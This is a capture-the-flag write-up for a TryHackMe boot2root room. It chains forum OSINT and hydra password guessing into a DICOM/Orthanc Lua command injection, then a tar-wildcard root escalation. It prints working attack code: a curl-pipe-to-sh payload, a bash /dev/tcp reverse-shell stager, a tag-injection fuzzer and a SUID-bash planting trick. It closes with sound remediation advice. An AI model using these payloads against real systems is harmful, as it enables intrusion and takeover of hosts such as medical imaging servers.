---
title: "SQ3: Doctor's Orders — forum OSINT to a DICOM/Orthanc Lua RCE and a tar-wildcard root"
date: 2026-12-07 20:00:00 +0000
categories: ["Advent of Cyber 2026", "Boot2Root"]
tags: [boot2root, osint, password-cracking, dicom, orthanc, lua, command-injection, tar-wildcard, privesc, linux]
lang: en
ctf: "TryHackMe — Advent of Cyber 2026"
category_label: "Boot2Root"
difficulty: medium
flag_format: "THM{...}"
author: alwil17
toc: true
---

> **TL;DR** — The clinic's web portal is a town-themed social network. Reading the "Town Cryer"
> forum identifies the attacker ("Bandit Yeti") and — in his own posts — his password recipe:
> a favourite word plus a year, reused everywhere. `cewl` + `hydra` recover his board password;
> the same credentials unlock "PeakBook", where a blackmail thread with Dr Will includes a
> photographed X-ray console leaking a **DICOM AE title**. That title is the only credential a
> hidden **Orthanc Storage SCP** (port `11112`) requires. Orthanc's `archive.lua` feeds an
> un-sanitised `StudyInstanceUID` into `os.execute`, giving command injection → reverse shell as
> `orthanc` → `user.txt`. A root cron runs `tar czf … *` inside an `orthanc`-writable directory,
> so a **tar wildcard injection** yields a SUID root shell → `root.txt`.
>
> *Flags, the cracked password, the AE title and all IP addresses are redacted below.*

## 1. Briefing

### Description
> *Help Sheriff Hashley find out what's wrong with Dr. Will.*
>
> Dr. Will of the Cypher Creek Clinic has been distracted, missing appointments and gone quiet
> with patients. The Sheriff suspects "Bandit Yeti". Trace the attacker's footprints, retrace how
> he got into the clinic's system, repeat the break-in for the user flag, then take full control.

### Target
| Field | Value |
|-------|-------|
| Host | `<machine-ip>` (set `TARGET`) |
| Ports | `22/tcp` SSH (key-only), `8080/tcp` HTTP (Gunicorn) — and a hidden `11112/tcp` DICOM |
| Flag format | `THM{...}` |

### Constraints
- SSH offers **no password authentication** (publickey only), so the foothold is not an SSH brute.
- The board login has **no lockout / rate-limit** — confirmed later in the on-box admin guide — so
  online password-guessing is viable.

## 2. Environment & prerequisites

```bash
export TARGET=<machine-ip>        # from the room page
export LHOST=<your-tun0-ip>       # ip a show tun0
```

| Tool | Purpose |
|------|---------|
| `nmap` | port/service discovery |
| `cewl` | scrape the site into a wordlist |
| `hydra` | online password guessing against the forum login |
| `pynetdicom` / `dcmtk` | DICOM C-ECHO / C-STORE |
| `nc`, `python3` | listener + HTTP stager for the reverse shell |

## 3. Reconnaissance

**Objective — map the attack surface.**

```bash
nmap -p- --min-rate 5000 -T4 -Pn -oG ports.gnmap "$TARGET"
nmap -sC -sV -p22,8080 -Pn -oN nmap.txt "$TARGET"
```

```
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu
8080/tcp open  http    Gunicorn
|_http-title: The CypherCreek Cyberspace
```

The web app is a nostalgic "90s town portal" (`webmaster@cyphercreek.town`) linking several
sub-sites:

```
/towncryer  /peakbook  /trekkie  /gazette  /weather  /library  /handlehunter  /guestbook
```

> The scenario repeatedly says *imaging system*, *X-ray console*, *patient records*. Those are recon
> hints, not flavour — they point at **DICOM**, a port the fast sweep hides (see §7).

## 4. Analysis

The chain is narrative-driven; each stage hands you the credential for the next.

1. **The forum is the attacker's diary.** The "Town Cryer" board (`/towncryer`) has members, threads
   and profiles. Three posts matter:
   - *"Password managers - worth it?"* — a member demonstrates the attack and states the recipe:
     *"ran [a member's public posts] through a scraper into a wordlist, and had their login in about
     two minutes flat. Folks pick a word they love, slap a year on the end."* The attacker replies
     defending reuse: *"I've used the same login for years… everywhere I go."*
   - *"Cobble's Bakery appreciation thread"* — the attacker leaks the *word*: *"named my old cabin
     dog after my fav dessert, #&lt;redacted&gt;."* Signature: *"Always one step ahead."*
   - *"Ridge Trail conditions"* — motive: *"Nobody knows the back paths round Clinic Road better than
     me… you'd be amazed what you pick up walking past the same windows every night."*

   His profile (`/towncryer/member/<attacker>`) reads *"Independent contractor… other people's
   business."* → this is the "Bandit Yeti".

2. **Password reuse is the pivot.** Recipe + reuse means his cracked forum password opens every
   other site, including the members-only "PeakBook".

3. **PeakBook leaks the imaging credential.** His DMs contain a blackmail thread with Dr Will and a
   photo of the modality console exposing the **DICOM AE title** of the "County PACS".

4. **DICOM is the foothold.** A hidden Orthanc Storage SCP accepts images only from a peer
   presenting that AE title, and its receive hook shells out on un-sanitised tag values.

5. **A root cron is the escalation.** It archives an `orthanc`-writable directory with `tar … *`.

## 5. Exploitation

### Stage 1 — Identify the victim

```bash
curl -s http://$TARGET:8080/towncryer/members
curl -s http://$TARGET:8080/trekkie/athletes         # one athlete maps to "Dr Will"
```

### Stage 2 — Recover the attacker's reused password

Replicate the attacker's own method: scrape the site, mangle his favourite word with years.

```bash
cewl -d 3 -m 3 -w cewl.txt http://$TARGET:8080/

python3 - > cand.txt <<'PY'
bases=['<favword>','<Favword>','<FAVWORD>']   # the dessert from his forum post
for b in bases:
    print(b)
    for y in range(1980,2027): print(b+str(y))
    for s in ['!','1','123','!1']: print(b+s)
PY

hydra -l <attacker-handle> -P cand.txt -s 8080 -f "$TARGET" \
  http-post-form "/towncryer/login:username=^USER^&password=^PASS^:Invalid username or password"
# → login: <attacker-handle>   password: <REDACTED>   (one capitalised word + a 4-digit year)
```

### Stage 3 — PeakBook → the DICOM AE title

PeakBook's form field is `login` (not `username`) and **POSTs to `/peakbook/` itself**:

```bash
curl -s -i -c pb.jar -X POST http://$TARGET:8080/peakbook/ \
  --data 'login=<attacker-handle>&password=<REDACTED>'            # 302 → logged in

curl -s -b pb.jar http://$TARGET:8080/peakbook/messages
curl -s -b pb.jar http://$TARGET:8080/peakbook/messages/<thread-id>
```

The thread is the attacker blackmailing Dr Will into photographing the X-ray console. Pull the
attachment:

```bash
curl -s -b pb.jar http://$TARGET:8080/peakbook/attachment/<id> -o console.png
```

The screenshot is a modality console; the "County PACS (Orthanc)" destination exposes
**AE Title (Called): `<AE_TITLE_REDACTED>`**, port `4242`, local AE `HAYWRD_XR1`.

> A DICOM **Application Entity (AE) Title** is treated as a shared secret here: the node only talks
> to a peer presenting the expected title.

### Stage 4 — DICOM foothold → RCE (user)

Confirm the hidden service and that only the trusted AE title is accepted:

```bash
nmap -Pn -sT -p11112 "$TARGET"          # open
pip install pynetdicom
```

```python
# echo.py
import os; from pynetdicom import AE; from pynetdicom.sop_class import Verification
AET='<AE_TITLE_REDACTED>'
ae=AE(ae_title=AET); ae.add_requested_context(Verification)
a=ae.associate(os.environ['TARGET'],11112,ae_title=AET)
print('ESTABLISHED' if a.is_established else 'REJECTED')
if a.is_established: print('echo',hex(a.send_c_echo().Status)); a.release()
```

The association reports `OFFIS_DCMTK_367` and accepts **Verification + Storage** SOP classes only →
an **Orthanc Storage SCP**. Orthanc's per-instance Lua hook builds a path from DICOM tags and shells
out; the `Clean()` filter strips only `/ \` and whitespace, so `;` and `${IFS}` survive. Fuzz which
tag reaches the shell (space-free payloads, ≤64 chars for UID VRs) — callbacks fire from
`StudyInstanceUID` (and `PatientID`). Full fuzzer in Appendix A.

**Root cause** — `/etc/orthanc/lua/archive.lua`:

```lua
function Clean(s)
   s = string.gsub(s, "/", "-"); s = string.gsub(s, "\\", "-")
   s = string.gsub(s, "%s+", "_"); return s          -- blacklist: misses ; $ | `
end
function OnStoredInstance(instanceId, tags, ...)
   local folder = ARCHIVE_ROOT.."/"..Clean(tags["PatientID"]).."/"..Clean(tags["StudyInstanceUID"])
   os.execute("mkdir -p " .. folder)                 -- → command injection
end
```

Reverse shell — serve the stager at the web root to avoid `/`, and `${IFS}` to avoid spaces:

```bash
nc -lvnp 4444 &
cat > stager.py <<'PY'
import http.server, socketserver, os
P=("bash -c 'bash -i >& /dev/tcp/%s/4444 0>&1' &\n"%os.environ['LHOST']).encode()
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(s): s.send_response(200); s.send_header('Content-Length',str(len(P))); s.end_headers(); s.wfile.write(P)
socketserver.TCPServer.allow_reuse_address=True
socketserver.TCPServer(('0.0.0.0',8000),H).serve_forever()
PY
python3 stager.py &
# C-STORE one object with:  StudyInstanceUID = ";curl${IFS}<LHOST>:8000|sh;"
```

```
orthanc@...:/$ id
uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)
orthanc@...:/$ cat /var/lib/orthanc/user.txt
```

### Stage 5 — Privilege escalation → root (tar wildcard)

```bash
cat /etc/cron.d/*
# */5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh
# backup-archive.sh:  cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

The `*` globs inside a directory the `orthanc` user writes. Plant `tar` option-files
(GTFOBins `tar` → `--checkpoint-action`); no `#!` shebang (a `!` triggers history expansion):

```bash
cd /var/lib/orthanc/archive
printf '%s\n' 'cp /bin/bash /tmp/rootbash' 'chmod 4777 /tmp/rootbash' > pwn.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh pwn.sh'
# wait ≤5 min for the root cron, then:
/tmp/rootbash -p -c 'id; cat /root/root.txt'     # euid=0(root)
```

Clean up afterwards:

```bash
/tmp/rootbash -p -c 'cd /var/lib/orthanc/archive; rm -f -- "--checkpoint=1" "--checkpoint-action=exec=sh pwn.sh" pwn.sh /tmp/rootbash'
```

## 6. Flag

```
user.txt → THM{...}        (redacted)
root.txt → THM{...}        (redacted)
```

## 7. Dead ends & troubleshooting

- **Fast `-p-` hid the DICOM port.** The initial high-rate sweep reported only `22` and `8080`;
  `11112/tcp` only surfaced on a targeted `nmap -sT -p104,2762,4242,8042,11112`. When a scenario
  screams "imaging", scan the medical ports explicitly.
- **SSH password-spray was a trap.** SSH is publickey-only (`method reply 4` — "does not support
  password authentication"), so hydra against SSH is pointless. The crackable login is the *web* board.
- **Wrong login field / endpoint on PeakBook.** POSTing `username=` to `/peakbook/login` 404s; the
  form uses `login=` and submits to `/peakbook/` itself.
- **DICOM C-FIND returned nothing.** The SCP accepts Storage SOP classes but not Query/Retrieve, so
  enumerate images by sending, not querying. Confirm by listing accepted presentation contexts.
- **Payload encoding.** Spaces break the injected filename → use `${IFS}`. UID value representations
  cap at 64 chars, and `/` is rewritten by `Clean()` → serve the stager at the web root and pipe to
  `sh` so the payload needs neither spaces, `/`, nor >64 chars.
- **`#!` wrecked the payload file.** Writing a shebang via an interactive bash triggered history
  expansion (`!/bin/sh: event not found`). The checkpoint runs `sh pwn.sh`, so drop the shebang.

## 8. Lessons & remediation

| Weakness | Root cause | Fix |
|----------|-----------|-----|
| Password profiling from public posts | Reused "word + year" password; no MFA/lockout | Password manager, MFA, rate-limit + lockout |
| DICOM accepts anyone with the AE title | AE title treated as a secret; no transport auth | DICOM-TLS; allow-list calling AE **by source IP**; no anonymous C-STORE |
| Orthanc Lua RCE | DICOM tag value passed to `os.execute`; blacklist `Clean()` | Never shell out on tag data; validate UIDs `^[0-9.]+$`, quote/escape, use REST API |
| tar wildcard privesc | Root cron runs `tar … *` over an attacker-writable dir | Explicit file list or `tar -C dir -czf out .`; run backups unprivileged |
| Imaging port internet-reachable | No network segmentation | Firewall DICOM off untrusted networks |

## Appendix A — DICOM C-STORE injection fuzzer

```python
# send.py — one object per field, each calling back to a distinct port.
# Swap the single StudyInstanceUID line for the curl|sh payload to pop the shell.
import os
from pydicom.dataset import Dataset, FileMetaDataset
from pydicom.uid import ExplicitVRLittleEndian, generate_uid
from pynetdicom import AE
from pynetdicom.sop_class import SecondaryCaptureImageStorage
HOST=os.environ['TARGET']; PORT=11112; AET='<AE_TITLE_REDACTED>'; L=os.environ['LHOST']
fields={'StudyInstanceUID':8001,'SeriesInstanceUID':8002,'SOPInstanceUID':8003,
        'PatientID':8004,'PatientName':8005}
ae=AE(ae_title=AET); ae.add_requested_context(SecondaryCaptureImageStorage)
for f,p in fields.items():
    ds=Dataset(); ds.PatientName='T^P'; ds.PatientID='PID1'
    ds.StudyInstanceUID=generate_uid(); ds.SeriesInstanceUID=generate_uid()
    ds.SOPInstanceUID=generate_uid(); ds.SOPClassUID=SecondaryCaptureImageStorage
    ds.Modality='OT'; ds.SamplesPerPixel=1; ds.PhotometricInterpretation='MONOCHROME2'
    ds.Rows=2; ds.Columns=2; ds.BitsAllocated=8; ds.BitsStored=8; ds.HighBit=7
    ds.PixelRepresentation=0; ds.PixelData=b'\x00'*4
    setattr(ds,f,';curl${IFS}%s:%d;'%(L,p))          # injection point under test
    fm=FileMetaDataset(); fm.MediaStorageSOPClassUID=ds.SOPClassUID
    fm.MediaStorageSOPInstanceUID=ds.SOPInstanceUID; fm.TransferSyntaxUID=ExplicitVRLittleEndian
    ds.file_meta=fm; ds.is_little_endian=True; ds.is_implicit_VR=False
    a=ae.associate(HOST,PORT,ae_title=AET)
    if a.is_established:
        try: print(f,'->',p,hex(a.send_c_store(ds).Status)); a.release()
        except Exception as e: print(f,'ERR',e)
```

## Appendix B — Raw evidence (trimmed)

The attacker's activity is preserved in `/var/lib/orthanc/dicom-access.log`: a rogue node
(IP redacted) ran `C-FIND *`, then `C-MOVE`'d every study to itself and `DELETE`'d the originals —
the stolen and wiped patient records that were making Dr Will "distracted".
